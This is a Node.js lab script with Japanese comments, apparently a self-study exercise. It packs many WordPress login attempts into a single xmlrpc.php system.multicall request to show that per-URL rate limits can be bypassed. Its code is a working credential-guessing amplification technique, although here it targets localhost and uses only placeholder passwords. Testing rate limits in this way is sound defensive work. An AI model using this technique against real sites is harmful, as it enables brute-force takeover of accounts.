// xmlrpc.php の system.multicall に、1 回の POST で何個のログイン試行を詰められるかを測る（day84 ステップ4）
// 当てるためではなく、URL 単位の回数制限（limit_req）を 1 要求あたりの試行数ですり抜けられることを見る
const URL = process.argv[2] || 'http://localhost:8084/xmlrpc.php';
const N = Number(process.argv[3] || 50);
const correct = process.env.CORRECT_PASSWORD; // 1 個だけ正しいのを混ぜて、本当に判定されるか見る

// wp.getUsersBlogs（ユーザー名・パスワードで認証する呼び出し）を N 個まとめる
const one = (user, pass) => `<value><struct>
  <member><name>methodName</name><value>wp.getUsersBlogs</value></member>
  <member><name>params</name><value><array><data>
    <value><string>${user}</string></value><value><string>${pass}</string></value>
  </data></array></value></member>
</struct></value>`;

const calls = [];
for (let i = 0; i < N; i++) {
  const pass = (correct && i === N - 1) ? correct : `wrong-${i}`;
  calls.push(one('admin', pass));
}
const body = `<?xml version="1.0"?><methodCall><methodName>system.multicall</methodName>
<params><param><value><array><data>${calls.join('')}</data></array></value></param></params></methodCall>`;

const t0 = performance.now();
const res = await fetch(URL, { method: 'POST', headers: { 'Content-Type': 'text/xml' }, body });
const text = await res.text();
const ms = Math.round(performance.now() - t0);

// 応答は <value> が N 個の配列。失敗は faultCode 403、成功は isAdmin などが返る
const faults = (text.match(/faultCode/g) || []).length;
const blogs = (text.match(/isAdmin/g) || []).length;
console.log(`POST 1 回 → HTTP ${res.status}, ${ms}ms`);
console.log(`詰めた試行: ${N} / 返った失敗(faultCode): ${faults} / 成功(isAdmin): ${blogs}`);
if (res.status !== 200) console.log(text.slice(0, 200));
